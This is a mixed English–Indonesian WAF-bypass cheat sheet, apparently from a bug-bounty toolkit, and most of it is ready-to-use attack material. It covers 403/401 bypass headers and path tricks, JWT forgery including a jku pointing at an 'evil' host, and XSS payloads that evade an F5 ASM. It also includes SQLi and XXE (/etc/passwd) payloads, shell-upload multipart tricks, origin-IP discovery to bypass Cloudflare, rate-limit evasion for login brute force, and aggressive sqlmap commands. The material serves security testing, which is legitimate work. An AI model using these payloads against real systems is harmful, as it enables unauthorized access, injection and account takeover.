## WAF BYPASS REFERENCE

WAF bypass techniques compiled from disclosed bug bounty reports, PortSwigger, PayloadsAllTheThings, and public security research.

### Soft Block Detection (200 OK ≠ Bypass)

WAF vendors often return **HTTP 200 OK with a block page** to confuse attackers:
- Cloudflare JS challenge: `200 OK` + `cf-challenge-form` body
- F5 BIG-IP: `200 OK` + "The requested URL was rejected" + `Support ID: xxxx`
- Imperva: `200 OK` + CAPTCHA page + `_Incapsula_Resource`
- Custom enterprise WAFs: `200 OK` + "Your request has been blocked. Log ID: WAF-..."
- AWS + CloudFront custom error pages: may return `200` or `403` depending on config

**Verdict system in `tools/bypass_403.sh`:**

| Verdict | Meaning | Action |
|---|---|---|
| `bypassed` | Status OK + body diverges from block baseline + no vendor signature | Escalate endpoint |
| `needs_review` | Ambiguous — status looks OK but body unclear | Manual check required |
| `blocked` | Body matches block signature OR length ≈ block baseline | Keep trying |

**401 and 500 are POSITIVE bypass signals:**
- `401 Unauthorized` = you reached the auth middleware (past WAF edge)
- `500 Internal Server Error` = payload triggered backend exception (SQLi/SSTI lead)
- `502/503` = you reached origin (WAF forwarded the request)

**Block baseline:** `bypass_403.sh` samples the target host with a known-bad XSS payload (`/?_waftest=<script>...`) before running probes. It stores the block response length. A bypass probe is only confirmed if:
1. Status ∈ {200, 201, 204, 301, 302, **401, 500, 502, 503**}
2. Body does NOT match vendor block signatures
3. Body length diverges from block baseline by >5%

**WAF Log IDs — also extract them:**

| WAF | Log ID Location | Value for Hunting |
|---|---|---|
| Cloudflare | `CF-Ray: 8a3b...-NRT` | PoP code = origin region hint |
| F5 BIG-IP | Body: `Support ID: 1234567890123456789` | Timestamp encoded in prefix |
| ModSecurity | Body: `[id "942100"]` | **Rule ID = tells you exactly which rule fired** |
| Imperva | Body: `incident ID: 12345-6789` | Sequence gap = traffic volume |
| AWS | Header: `X-Amzn-Trace-Id: Root=1-<hex-ts>-...` | Timestamp in hex |
| Generic | Body: `Log ID: WAF-20240512-xxxx` | Include in bug report for triage |

Log IDs extracted by `tools/bypass_403.sh` and `tools/waf_response_analyzer.py --classify`. Include them in reports — triage can verify directly from internal WAF logs.

### Status-Code kalibrasi baseline (WAJIB sebelum menyimpulkan status apa pun)

Status code hanya bermakna **relatif terhadap baseline host tersebut**. Aturan ini lahir dari pengalaman: 284 host sekaligus menghasilkan 502/503 seragam dan tampak seperti "open backend" padahal upstream-nya mati. Tanpa kalibrasi, satu host mati bisa dihitung sebagai belasan temuan palsu.

Probe baseline per host (random, bukan tebakan):

```bash
CAL="oc-cal-$(head -c8 /dev/urandom | xxd -p)"
curl -sk -o /dev/null -w "%{http_code} %{size_download}\n" "https://$HOST/$CAL"
curl -sk -o /dev/null -w "%{http_code} %{size_download}\n" "https://$HOST/$CAL/deep/path"
```

| Baseline (random path) | Target path | Verdict |
|---|---|---|
| `200` + HTML identik | `200` + HTML identik | **Bukan surface** — jangan lapor |
| `502`/`503` **seragam di semua path** | `502`/`503` | **Upstream mati** — DEAD, bukan temuan |
| `500` | `500`, body identik | **Service hidup, endpoint salah** — DEAD |
| `404` | `404` | Route tidak ada — DEAD |
| `404`/`502`/`500` | **`200` + JSON/data** | **HIT — LISTIK** |
| `401`/`403` | **`200` tanpa auth** | **HIT — unauth exposure** |
| `401` | `200` dengan header/field auth | **HIT — authz flaw** |

Catatan: `502/503` di atas berarti "WAF meneruskan ke origin" (sudah ada di tabel bypass), **TAPI** kalau seluruh path di host itu seragam 502/503, itu upstream mati — nol temuan. Perbedaannya hanya terlihat kalau ada baseline. `-ac` pada ffuf hanya mengkalibrasi filter per-path; kalibrasi lintas host tetap wajib manual.

### 405 / 404 Route-Exist Oracle

Status `405 Method Not Allowed` = **route ADA, verb salah**. Ini peta surface, bukan dead end — dan hanya terlihat bila kamu sweep verb, bukan cuma GET.

| Response | Arti | Tindakan |
|---|---|---|
| `404` | Route tidak ada | DEAD, lanjut |
| `405` + `Allow: PATCH, PUT, DELETE` | **Route ada** | Uji **setiap** verb di header `Allow` |
| `405` tanpa `Allow` | Route ada, daftar verb disembunyikan | Uji `PUT, PATCH, DELETE, OPTIONS` manual |
| `401`/`403` di verb itu | Route ada + protected | Catat di `surface.txt`; lanjut saat ACCESS_MODE kaya |
| `200` di verb tak terduga | Verb tak dibatasi / otorisasi tak diperiksa | **HIT** — uji otorisasi, kandidat IDOR/mass-assign |
| `OPTIONS` → `200` + `Allow`/`Access-Control-Allow-Methods` | Route ada + daftar method | Sumber terbaik untuk memetakan API |

Sweep verb minimum: `GET, POST, PUT, PATCH, DELETE, OPTIONS, HEAD`. Jalankan otomatis saat `ACCESS_MODE=UNAUTH` — di mode itu surface publik adalah satu-satunya sumber kebenaran. Contoh nyata: `GET /v1/users/{id}` → 405/401 sementara `PATCH /v1/users/{id}` → 401; route `PATCH` hanya terlihat lewat sweep verb, dan justru route itulah yang jadi kandidat IDOR paling bernilai.

> **Mandatory gate (`methods/restricted-bypass.md`):** setiap 401/403/404 mencurigakan
> diuji batasnya pada batch yang sama, bounded, dengan kontrol negatif. Sweep 40 varian
> hanya untuk route bernilai tinggi atau yang menunjukkan diferensial. Catat `[BATAS-xx]`
> dengan `BYPASSED`/`FAILED`/`WAF-WALL`/`AUTH-BLOCKED` + `E-<n>`. `401→404/405` adalah
> peta, bukan HIT; `200+data` berbeda baseline adalah HIT.

### 403 Bypass Quick Reference

| Category | Technique | Payload Example |
|---|---|---|
| IP spoofing | X-Forwarded-For | `X-Forwarded-For: 127.0.0.1` |
| IP spoofing | True-Client-IP | `True-Client-IP: 127.0.0.1` |
| IP spoofing | CF-Connecting-IP | `CF-Connecting-IP: 127.0.0.1` |
| IP spoofing | X-Originating-IP | `X-Originating-IP: 127.0.0.1` |
| IP spoofing | X-ProxyUser-Ip | `X-ProxyUser-Ip: 127.0.0.1` |
| IP spoofing | Client-IP | `Client-IP: 127.0.0.1` |
| IP spoofing | Forwarded RFC 7239 | `Forwarded: for=127.0.0.1` |
| IP spoofing | X-Remote-Addr | `X-Remote-Addr: 127.0.0.1` |
| IP spoofing | X-Remote-IP | `X-Remote-IP: 127.0.0.1` |
| IP spoofing | Via | `Via: 1.1 127.0.0.1` |
| URL rewrite | X-Original-URL | `X-Original-URL: /admin` |
| URL rewrite | X-Rewrite-URL | `X-Rewrite-URL: /admin` |
| URL rewrite | X-Forwarded-Host | `X-Forwarded-Host: localhost` |
| URL rewrite | X-Custom-IP-Authorization | `X-Custom-IP-Authorization: 127.0.0.1` |
| Method override | X-HTTP-Method-Override | `X-HTTP-Method-Override: GET` |
| Method tampering | Verb swap | `POST /admin`, `PUT /admin`, `TRACE /admin` |
| Path encoding | URL-encoded slash | `/admin/%2e/`, `/admin%2F` |
| Path encoding | Double URL-encoded | `/admin/%252e/`, `/admin%252F` |
| Path encoding | Unicode overlong | `/admin/%c0%2e/`, `/admin/%c0%af/` |
| Path tricks | Semicolon | `/admin;/`, `/admin/.;/` |
| Path tricks | Double-dot semicolon | `/admin/..;/`, `/admin..;/` |
| Path tricks | Trailing dot/slash | `/admin/.`, `/admin//`, `/.admin` |
| Path tricks | Whitespace | `/admin%20`, `/admin%09`, `/admin%0a` |
| Path tricks | Suffix injection | `/admin.json`, `/admin.html`, `/admin.css`, `/admin#` |
| URL rewrite | X-Override-URL | `X-Override-URL: /admin` |
| Parameter tricks | Admin/debug/feature flag | `?admin=true`, `?debug=1`, `?feature=x`, `?role=admin` |
| Protocol | HTTP version / request line | HTTP/1.0 vs 1.1 vs 2; absolute-form `--request-target` |
| Auth context | Session/JWT manipulation | unauth vs low-priv vs high-priv; expired cookie; JWT claims |

### 401/403 Bypass — Family Modern (2024–2026)

Tambahan untuk tabel di atas. **Urutkan dari murah → mahal**; catat tiap percobaan di `PROBES.md` (HIT/DEAD/N-A + bukti). Semua request pakai `curl --path-as-is` (tanpa ini curl menormalkan path sendiri dan hasilnya palsu); untuk differential HTTP/2 vs HTTP/1.1 uji keduanya (`--http2-prior-knowledge` vs `--http1.1`).

**1) Static-extension query bypass (`?/x=.js`) — trik WAF/auth berbasis ekstensi**

| Payload | Target aturan yang dilewati |
|---|---|
| `/admin?/x=.js` | WAF/auth yang allow bila raw-URL berakhiran `.js` (query ikut diperiksa) |
| `/admin?/x=.css`, `/admin?x=.js`, `/admin?/.js` | variasi parser query |
| `/admin?%2f/x=.js`, `/admin?a=/x=.js`, `/admin?/x=.js&a=1`, `/admin?/x=.js/` | bypass parser diff antar layer |
| `/admin?/x=.json|.jsp|.php|.png`, `?x=.map` | ekstensi lain yang di-allowlist |

Berlaku bila edge/WAF punya rule "static file tanpa auth" dan backend mengabaikan query string. Uji juga `.json`/`?format=json` (DRF format suffix) — bukan bypass auth, tapi bisa membuka representasi lain.

**2) Parser differential & canonicalization** (layer A parse beda dengan layer B)

| Payload | Efek yang dicari |
|---|---|
| `/admin%3f`, `?` encoded di path | satu layer decode `%3F` → query; layer lain tetap path |
| `/admin%23` | decode → fragment; backend potong |
| `/admin%00` | truncation (server lama) vs 400 |
| `/api%2fadmin`, `/api/admin%2f` | decode slash berbeda antar proxy (Envoy vs nginx vs app) |
| `%252e%252e%252f`, `.%2e/`, `%2e%2e%3b` | double-decode |
| `%c0%ae%c0%ae/` (overlong), `%ef%bc%8f` (fullwidth `/`) | Unicode decoder mismatch |
| `/ADMIN/`, `/Admin/` | route matching case-sensitive (edge case-sensitive = fallback statis, bukan bypass) |

**3) Route-matcher discrepancy (auth ditempel ke match rute, router beda)**

- `;/`, `;.css`, `;.js`, `;jsessionid=x`, `%3b` → cari `401 → 404 route-not-found` = **auth terlewati tapi router tak menemukan rute**. Ini **bukan** HIT data; hanya peta. Lanjut cari varian yang tetap resolve ke rute asli.
- `..;/`, `/x/../`, `..%2f`, `..%3b` (Spring/Tomcat matrix) — uji apakah normalisasi memotong segmen sebelum auth.
- **Trailing slash / exact-route**: `/api/x` (401) vs `/api/x/` (404) → cek apakah varian yang 404 sebenarnya backend lain tanpa auth.
- **`308 APPEND_SLASH`**: `%09`/`%23`/`%3f` di ujung path sering hanya redirect ke path terlindungi — **ikuti redirect**, jangan klaim bypass.

**4) Trusted-header SSO injection** (hanya bila ada pola oauth2-proxy / ingress-nginx / authelia)

```
X-Forwarded-User: admin@target.com        X-Auth-Request-User: admin@target.com
X-Auth-Request-Email: admin@target.com    X-Authenticated-User: admin@target.com
X-Authenticated-Email: admin@target.com   X-WEBAUTH-USER: admin@target.com
Remote-User: admin@target.com             Remote-Email: admin@target.com
X-Forwarded-Email / X-Forwarded-Preferred-Username / X-User / X-User-Id / X-Account-Id
```
Plus header app-spesifik hasil JS mining (contoh nyata: `X-Dbt-User-Id`, `X-Dbt-Account-Id`). Kirim bareng `Cookie` kosong; bandingkan dengan kontrol.

**5) IP allowlist spoof — pakai IP yang "dipercaya" target**

- Cari IP egress/internal target bocor publik: `/api/v2/constants`, `/config.json`, error pages, docs → spoof via `X-Forwarded-For`, `X-Real-IP`, `X-Client-IP`, `X-Originating-IP`, `X-Remote-IP`, `X-Remote-Addr`, `X-Custom-IP-Authorization`, `True-Client-IP`, `CF-Connecting-IP`, `Via`/`Forwarded`.
- Range internal (`127.0.0.1`, `10.x`, `192.168.x`, `::1`, `0.0.0.0`) + egress IP target sendiri (bukan IP kita) — hanya relevan bila auth berbasis IP, bukan token. Jika semua 403 identik = auth bukan IP-based → stop.

**6) JWT verifier attacks (untuk 401 Bearer)**

| Serangan | Payload | Respons "aman" (expected modern) |
|---|---|---|
| alg:none | `{"alg":"none"}` + signature kosong | 401 `Invalid token` |
| Key confusion | HS256 ditandatangani **public key JWKS** (ambil dari `/.well-known/jwks.json` `x5c`) | 401 `invalid signature` |
| Weak secret | HS256 dengan `secret`, `""`, `changeme`, nama produk | 401 `invalid signature` — lanjut `hashcat -m 16500` hanya jika signature diterima (status berubah) |
| Header injection | `kid: ../../etc/passwd`, `jku: https://evil/jwks`, `x5u`, `jwk` inline | 500/401; `kid` traversal = HIGH bila terbaca |

Verifikasi order: alg-none → HS256-public-key → weak secret → kid/jku. **Jangan** brute-force secret tanpa bukti verifier menerima alg kita.

**7) Envoy/Istio/CloudFront-specific**

- `x-envoy-original-path`, `x-envoy-original-url`, `x-forwarded-uri`, `x-original-uri` → bila ingress memakai header ini untuk route check.
- `--request-target "https://host/protected"` (absolute-form request line), `--request-target "//host/protected"` (protocol-relative) → parser differential.
- `Host: host:443` / `Host: host.` / `Host: localhost` → vhost default bisa tanpa auth (sinyal: 406/404 dari server berbeda).
- `X-Forwarded-Host`, `X-Forwarded-Prefix`, `X-Forwarded-Proto`, `X-HTTP-Method-Override`, `X-Original-Method` → manipulasi route/method di layer proxy.

**8) Verdict discipline (anti-false-positive — penting di stack modern)**

| Observasi | Arti |
|---|---|
| `401 → 404` (route-notfound JSON) | auth gate dilewati, rute tak ada — **bukan HIT**; catat sebagai peta |
| `401 → 405` dengan `Allow:` | request sampai router — pakai `Allow` untuk verb sweep |
| `403 → 308 → 403` (setelah follow) | canonical redirect — **bukan** bypass |
| `403 → 200 (SPA catch-all, body = baseline)` | fallback statis — **bukan** bypass; wajib bandingkan body vs baseline |
| `403 → 200 + JSON/data milik target` | **HIT** — PoC + kontrol |
| Semua payload → 401/403 identik, termasuk header IP/JWT | implementasi auth solid — tutup dengan ≥2 teknik/famili, tulis DEADENDS |

Test-order baku (≈1 menit/endpoint, bounded): baseline kontrol → `?/x=.js` suffix → `%3f/%23/%09` canonical → `;/`+`..;/` matrix → `%2f` encode → case → verb sweep → trusted headers → IP spoof (egress target) → request-target → JWT. Catat hasil per baris; `DEAD` hanya setelah ≥2 teknik/famili terbukti ditolak.

### WAF Fingerprint Signatures

| WAF | Indicator |
|---|---|
| Cloudflare | `cf-ray:` header, `__cfduid`/`__cf_bm` cookie, "Attention Required" block page |
| AWS WAF | 403 with `x-amzn-requestid:`, `x-amzn-trace-id:`, `x-amz-cf-id:` headers |
| Akamai | `akamai-x-*` headers, "Access Denied" + reference number block page |
| Imperva/Incapsula | `incap_ses_*`, `visid_incap_*` cookies, `X-CDN: Imperva` |
| ModSecurity | `mod_security` or `NAXSI` in 4xx response body |
| F5 BIG-IP ASM | `TS01abcdef` style cookie, `F5-TrafficShield` header | |
| F5 LTM + ASM + Bot Defense (varian umum) | `BIGipServer...`, `f5avra*..._session_`, `f5_cspm`, `TS*` (domain-wide), block page "LTM WAF Block"/"Akses ini ditolak … Support ID" (kode numeric panjang, sertakan di laporan) | |
| Barracuda | `barra_counter_session` cookie |
| Wordfence | "Generated by Wordfence" in block page |
| Sucuri | `X-Sucuri-ID` header |

### Vendor-Specific Bypass Table

| WAF | Bypass Vector | How It Works |
|---|---|---|
| Cloudflare | `Transfer-Encoding: chunked` + `X-Forwarded-Host: localhost` | Chunked TE confuses CF parser |
| Cloudflare | Origin IP direct connection | Find via crt.sh/Shodan, bypass WAF entirely |
| AWS WAF | SQL comment splitting `UN/**/ION SE/**/LECT` | Rule-based scanner misses tokenised payload |
| AWS WAF | Oversized body (>8KB) | AWS skips inspection on cheap tier |
| Imperva | Unicode overlong `%c0%2e%c0%2e/admin` | Decoder mismatch with backend |
| Imperva | Parameter pollution `?id=1&id=2 UNION SELECT` | Inspects first value, backend uses last |
| F5 BIG-IP | Double-slash path `//admin` | Path normalisation difference |
| ModSecurity | Encoding stacking (URL + HTML + unicode) | OWASP CRS misses 3+ layer transforms |
| Akamai | `Pragma: akamai-x-cache-on` debug headers | Forces cache MISS, exposes uncached path |
| F5 LTM/ASM | **Oversize-param sig-scan skip** — pad nilai param ≥ ~5 KB sebelum payload (`?next=AAAA…(6000)"><svg onload=top.alert(1)>`) | ASM hanya memindai byte awal; pola yang 403 di URL pendek terekko utuh setelah pad. Kalibrasi: pad 4000 masih blok, 5000–6000 lolos (kasus nyata 2026-11) |
| F5 LTM/ASM | **De-fang event-handler regex dengan prefix objek** — `top.alert(1)`, `top.confirm(1)`, `window.alert` | Sig serupa `=alert(`/`onload=alert` tidak tangkap saat ada objek-prefix; `top.` tetap window-scope di browser paling biasa, jadi eksekusi tetap jalan |
| F5 LTM/ASM | Deteksi khusus: **drop koneksi (hang/RST)** untuk sig tertentu (`alert(` polos) vs 403 block-page | Pakai sebagai peta dua-level: sig `alert(` = drop, sig `on\w+\s*=` = 403. Catat di DEADENDS karena menghemat 25s timeout per percobaan |

#### F5 LTM/ASM Oversize-Param XSS Bypass (chain, kasus nyata 2026-11-05)

Konfigurasi classic yang berganti "valid terefleksi + WAF menolak `onload=`":

```
Refleksi: <input type="hidden" name="next" value="RAW">   # tanpa encoding, breakout "> valid
WAF:      F5 LTM + ASM + Bot Defense, TANPA CSP
```

Karakterisasi (semua terbukti):
| Probe | Hasil | Kesimpulan |
|---|---|---|
| `a=b` / `a%3Db` / `a%253Db` | 200 | `=` polos bukan pemicu |
| `onload=%3D`, `%253D`, `&#61;`, `%09=`| 403 | F5 decode URL multi-lapis + entity HTML; whitespace juga telanjang |
| `<script>` varian casing / `javascript:` | 403 | sig keras |
| POST body payload sama | 403 | F5 inspeksi body juga |
| pad 6000 + `onload=>` | **200 + refleksi utuh** | oversize-param bypass |
| pad 4000 + payload penuh | 403 | threshold di antara 4–5 KB |
| pad 6000 + `onload=alert(1)` | koneksi drop (hang) | sig `alert(` enforcement = drop, bukan 403 |
| pad 6000 + `onload=top.alert(1)` | 200 + **eksekusi JS** di browser | de-fang regex |

Prosedur singkat:
1. Tetsukan breakpoint ukuran: pad 1000/2000/4000/5000/6000 dengan payload penuh.
2. Setelah refleksi utuh, uji eksekusi via browser (dialog title/`top.alert(1)`).
3. PoC: URL 6 KB sering fatal di tool yang cap 2048-char (browser tabs.open dsb) — simpan sebagai file/launcher HTML yang `location.href` setelah user klik; untuk user copy-paste, tulis ke txt.

Remediasi yang menutup: encode output (`htmlspecialchars` ENT_QUOTES) + whitelist nilai param, cap panjang nilai param di ASM, dan CSP `script-src 'self'`.

### Encoding Bypass Reference

| Layer | Original | Encoded | Use Case |
|---|---|---|---|
| URL single | `'` | `%27` | Standard URL |
| URL double | `'` | `%2527` | Decoder runs once on edge |
| URL triple | `'` | `%25252527` | Aggressive proxy chain |
| Unicode JS | `'` | `'` | XSS in JS context |
| HTML decimal | `'` | `&#39;` | Reflected XSS in HTML |
| HTML hex | `'` | `&#x27;` | Reflected XSS in HTML |
| HTML entity pada attribute NAME | `=` | `&#61;` / `&equals;` | **DEAD di browser** (spec: attribute name tidak entity-decode) — tapi berguna untuk menebak kapan WAF decode-depth lebih dangkal dari parser |
| SQL comment | `SELECT` | `SE/**/LECT` | MySQL/Postgres tokeniser |
| MySQL version | `SELECT` | `/*!50000 SELECT*/` | MySQL-only execution |
| SQL whitespace | ` ` | `/**/`, `%0a`, `%0b`, `+` | Replace space in SQL |
| SQL operator | `OR` | `\|\|` | Token-class mismatch |
| SQL operator | `=` | `LIKE` | Avoid `=` token |
| Base64 XSS | `alert(1)` | `<svg onload=eval(atob('YWxlcnQoMSk='))>` | Bypass keyword filter |

Generate all variants with: `tools/waf_encoder.py "<payload>" --class sqli|xss|generic`

### Content-Type Confusion

| Technique | Effect |
|---|---|
| Dual Content-Type headers | Backend picks one, WAF picks the other |
| `application/json` for form data | WAF JSON rules vs form rules differ |
| `text/plain` with JSON body | Many WAFs skip text/plain body inspection |
| `charset=utf-16le` in part | Backend decodes correctly, WAF sees null-byte-padded garbage |
| Boundary case confusion | `boundary=x; BOUNDARY=y` exploits case-insensitive parser drift |

### Multipart Parser Confusion

| Technique | Effect |
|---|---|
| Boundary simplification (`boundary=x`) | Strips WebKit fingerprint, evades boundary-pattern rules |
| Null-byte in boundary (`--x\x00`) | Some parsers truncate at null, others don't |
| `Content-Disposition: form-data; name="f"; x=filename="shell.aspx"` | Payload hidden in sub-param |
| Post-terminator payload (extra part after `--x--`) | Standard parser ignores, lax parser processes |
| Per-part `Content-Type: image/jpeg` | Content scanner skips binary/image parts |
| Duplicate `filename=` param | Parser picks first value, scanner sees second |
| CRLF/LF mix between parts | Strict-CRLF parser breaks, lenient parser continues |

Generate variants with: `tools/multipart_mutator.py --file shell.aspx --field file`

### Origin Server Discovery (Cloudflare Bypass)

```bash
# Certificate transparency (pre-WAF origin)
curl -s "https://crt.sh/?q=%25.$TARGET&output=json" | jq -r '.[].name_value' | sort -u

# Shodan — search by SSL cert subject
shodan search "ssl.cert.subject.cn:$TARGET"

# Historical DNS records
curl -s "https://viewdns.info/iphistory/?domain=$TARGET"

# Direct origin: bypass CF entirely
curl --resolve "$TARGET:443:<origin-ip>" "https://$TARGET/admin"
```

### Bypass Decision Tree

```
Got 403?
├── Uji batas (`methods/restricted-bypass.md`): bounded dulu, sweep dalam hanya bila diferensial
│   ├── Hit → escalate the endpoint (may be Security Misconfiguration finding)
│   └── No hit → continue below
├── Fingerprint WAF (in bypass_403.sh output or wafw00f)
│   ├── Cloudflare → origin IP discovery + TE+XFH trick
│   ├── AWS WAF   → /**/ comment split + oversized body
│   ├── Imperva   → unicode overlong + param pollution
│   └── F5        → double-slash path + strip TS cookie
├── Payload blocked? tools/waf_encoder.py "<payload>" --class sqli|xss
│   └── Try each variant until 200 response
├── Upload endpoint? tools/multipart_mutator.py --file shell --field f
│   └── Try all 10 parser-confusion variants
└── 5 min total, still blocked → kill (5-minute rule)
```

### Junk Character Injection (Disrupt Tokenizers)

WAFs use tokenizers that split on operators/delimiters. Injecting garbage between tokens breaks the token stream while the backend parser ignores the noise:

```
<script>+-+-1-+-+alert(1)+-+-</script>
<BODY onload!#$%&()*~+-_.,:;?@[/|\]^`=alert(1)>
/?id=1+un/**/ion+sel/**/ect+1,2--
```

### Unicode Normalization (NFKD) XSS

Backend normalizes full-width/Unicode chars to ASCII after WAF inspection:

```html
＜img src⁼p onerror⁼＇prompt⁽1⁾＇﹥
<!-- NFKD → <img src=p onerror='prompt(1)'> -->

<marquee onstart=pr۰mpt()>
<!-- ۰ = Persian digit zero = 'o' under some normalizers -->
<!-- decoded: pr0mpt() — WAF misses because it's not "prompt" -->
```

Full-width Unicode characters (U+FF01–U+FF5E) map to ASCII after NFKD normalization. Persian/Arabic digits (۰–۹) can replace Latin digits. Test by sending these and checking if the server normalizes before execution.

### IBM037 / EBCDIC Charset Bypass

IIS decodes `charset=ibm037` (EBCDIC) in POST bodies. WAFs typically only handle UTF-8/ASCII and skip decoding:

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded; charset=ibm037

# Body encoded in IBM EBCDIC — WAF cannot read it, IIS decodes it
```

```python
# Python: encode payload in ibm037 for the request body
import urllib.parse
payload = "username=admin&password=test' OR '1'='1"
encoded = payload.encode('ibm037')
# Send encoded bytes in POST body
```

**Why it works:** The WAF only decodes the body as UTF-8. The payload is invisible to pattern matching. IIS (and some other Windows backends) decode IBM037 natively before passing to the application.

### JSON/XML Parser Differential (WAFFLED 2025)

**JSON — 557 unique bypass variants confirmed against Cloudflare/ModSecurity/GCP Cloud Armor:**

```http
# No Content-Type header — some WAFs skip inspection entirely
POST /api/endpoint HTTP/1.1
Host: target.com
# (omit Content-Type)

{"username": "admin' OR '1'='1"}

# Null byte between field name and colon — WAF JSON parser breaks
{"field1"\x00: "payload"}

# Quote replacement (null byte substituted for double quote)
{\x00field1\x00: "value"}
```

**XML — 299 unique bypass variants:**

```xml
<!-- Extra chars at DOCTYPE closure — confuses WAF's parser -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd"> ]X>
<foo>&xxe;</foo>

<!-- UTF-16 encode the entire XML payload -->
<!-- iconv -f utf-8 -t utf-16 payload.xml > payload_utf16.xml -->
<!-- Header: Content-Type: text/xml; charset=utf-16 -->
<!-- WAF sees garbage bytes; XML parser decodes charset correctly -->
```

### Hop-by-Hop Header Stripping

List headers in `Connection:` to force intermediate proxies to strip them. If the WAF reads these headers for access decisions BEFORE the proxy strips them, the bypass is achieved:

```http
GET /admin HTTP/1.1
Host: target.com
Connection: X-Forwarded-For, Keep-Alive
X-Forwarded-For: legitimate-IP
```

The proxy removes `X-Forwarded-For` before the request reaches the backend. Backend sees no XFF → defaults to allowing. WAF already blocked based on real IP, but now the backend has no IP to check.

**Standard hop-by-hop headers (strippable by listing in Connection:):**
```
Connection, Keep-Alive, Proxy-Authenticate, Proxy-Authorization,
TE, Trailer, Transfer-Encoding

Non-standard but often strippable:
Authorization, Cookie, X-Forwarded-For, X-Real-IP
```

**Attack scenario:** WAF allows only trusted IPs via X-Forwarded-For. Forge XFF header + list it in Connection: → proxy strips it → backend trusts the request.

### NGINX / Backend-Specific Path Bypass Characters

Characters that NGINX passes through but the backend treats as a path terminator/separator, causing access control mismatches:

| Backend | NGINX Version | Bypass Chars | Example |
|---|---|---|---|
| Node.js/Express | 1.22.0+ | `\xA0` (NBSP) | `/admin\xA0` |
| Node.js/Express | 1.16.1–1.20.2 | `\xA0`, `\x09`, `\x0C` | `/admin\x09` |
| Flask/Python | 1.22.0+ | `\x85`, `\xA0` | `/admin\x85` |
| Flask/Python | 1.16.1–1.20.2 | `\x85`,`\xA0`,`\x1F`,`\x1E`,`\x1D`,`\x1C`,`\x0C`,`\x0B` | `/admin\x0B` |
| Spring Boot | all | `;` (NGINX 1.20.2+), `\x09` | `/admin;` |
| PHP-FPM | any | `/index.php` path info | `/admin.php/index.php` |

```bash
# Node.js backend — NBSP bypass
curl $'https://target.com/admin\xA0'

# Spring Boot — semicolon separator
curl 'https://target.com/admin;'

# PHP-FPM — path info bypass
curl 'https://target.com/admin.php/index.php'
```

**ModSecurity path confusion:**
```
/foo%3f';alert(1);foo=         # %3f = ?, confuses path parser
/backup%2ebak                  # bypasses .bak extension block rule
```

**Spring Boot suffix pattern match (< v5.3):**
```
/admin.anything               # matches /admin route (useSuffixPatternMatch=true)
/admin.json
/admin.html
```

### Rate Limit Bypass — Endpoint Variation

Counters are often keyed on exact URL. Small variations reset the counter:

```
/api/v1/login
/api/v2/login          # different version → different counter key
/api/v1/Login          # case variation
/api/v1/login/         # trailing slash
/api/v1/login%20       # URL-encoded space (decoded by backend, not by counter)
/api/v1/login?x=1     # added dummy parameter
/api/v1/login#anchor   # fragment (ignored by server, resets counter)
```

**Null byte / character variation for email-based counters:**
```
/reset-password?email=victim@test.com%00
/reset-password?email=victim@test.com%0d
/reset-password?email=victim%2b1@test.com    # Gmail ignores +alias
/reset-password?email=victim+abc@test.com    # Different string, same inbox
```

### Rate Limit Bypass — Protocol-Level Techniques

```bash
# HTTP/2 multiplexing — send 100+ requests in ONE TCP connection
# WAF/rate limiter counts per connection, not per stream
# Use Turbo Intruder in Burp (race conditions tab)
curl --http2-prior-knowledge -d @requests.txt https://target.com/api/otp

# WebSocket upgrade — after upgrade, each message bypasses per-HTTP-request counters
# Connect once, then flood WS messages through the single persistent connection

# GraphQL aliasing — one HTTP request = N mutation attempts
{
  attempt1: login(username: "admin", password: "pass1") { token }
  attempt2: login(username: "admin", password: "pass2") { token }
  attempt3: login(username: "admin", password: "pass3") { token }
  # ... up to 100+ aliases in one request
}

# gRPC bidirectional streaming — messages are not individual HTTP requests
# Rate limiter on HTTP layer doesn't see individual gRPC frames
```

**Timing exploitation:**
```
Window reset attack: burst requests timed to arrive just after rate-limit window resets
  → effectively doubles throughput (burst before reset + burst after)

Slow HTTP: space requests just under detection threshold
  → ffuf -rate 1 -p 5   (1 req/s, 5s pause)
```

### SQLmap Tamper Scripts Reference

```bash
# Single tamper
sqlmap -u "https://target.com/page?id=1" --tamper=space2comment

# Multiple tampers (applied in order left to right)
sqlmap -u "https://target.com/page?id=1" \
  --tamper=between,bluecoat,charencode,randomcase,space2comment \
  --random-agent --delay=2 --level=5 --risk=3
```

**Complete tamper reference:**

| Script | What It Does | Best For |
|---|---|---|
| `apostrophemask` | `'` → UTF-8 full-width `＇` | All |
| `apostrophenullencode` | `'` → `%00%27` | All |
| `base64encode` | Base64-encode entire payload | All |
| `between` | `>` → `NOT BETWEEN 0 AND` | MSSQL/MySQL/Oracle/PG |
| `bluecoat` | space → `%09` (tab) | MySQL, BlueCoat SGOS |
| `chardoubleencode` | double URL-encode all chars | All |
| `charencode` | URL-encode all chars | All |
| `charunicodeencode` | `%uXXXX` encoding | MSSQL/MySQL/ASP.NET |
| `commalesslimit` | `LIMIT 2,3` → `LIMIT 3 OFFSET 2` | MySQL |
| `equaltolike` | `=` → `LIKE` | MSSQL/MySQL |
| `greatest` | `>` → `GREATEST()` | MySQL/Oracle/PG |
| `halfversionedmorekeywords` | space → `/*!0` | MySQL |
| `lowercase` | all keywords lowercase | All |
| `modsecurityversioned` | `AND` → `/*!12345AND*/` | MySQL + ModSecurity |
| `modsecurityzeroversioned` | `AND` → `/*!0AND*/` | MySQL + ModSecurity |
| `multiplespaces` | single space → multiple spaces | All |
| `nonrecursivereplacement` | `union` → `uniunionon` | All |
| `overlongutf8` | overlong UTF-8 encoding | All |
| `percentage` | `select` → `s%e%l%e%c%t` | MSSQL |
| `randomcase` | `INSERT` → `INseRt` | All |
| `randomcomments` | insert `/**/` randomly | MySQL |
| `securesphere` | append `and '0having'='0having'` | All |
| `space2comment` | space → `/**/` | All |
| `space2dash` | space → `--\n` | MSSQL/SQLite |
| `space2hash` | space → `%23\n` | MySQL |
| `space2mssqlblank` | space → random MSSQL blanks | MSSQL |
| `space2mysqlblank` | space → random MySQL blanks | MySQL |
| `space2plus` | space → `+` | All |
| `space2randomblank` | space → random `%09/%0A/%0C/%0D` | All |
| `symboliclogical` | `AND` → `%26%26`, `OR` → `\|\|` | All |
| `unionalltounion` | `UNION ALL SELECT` → `UNION SELECT` | All |
| `unmagicquotes` | `'` → `%bf%27` (GBK multi-byte) | MySQL (magic_quotes) |
| `uppercase` | all keywords uppercase | All |
| `versionedkeywords` | `union` → `/*!union*/` | MySQL |
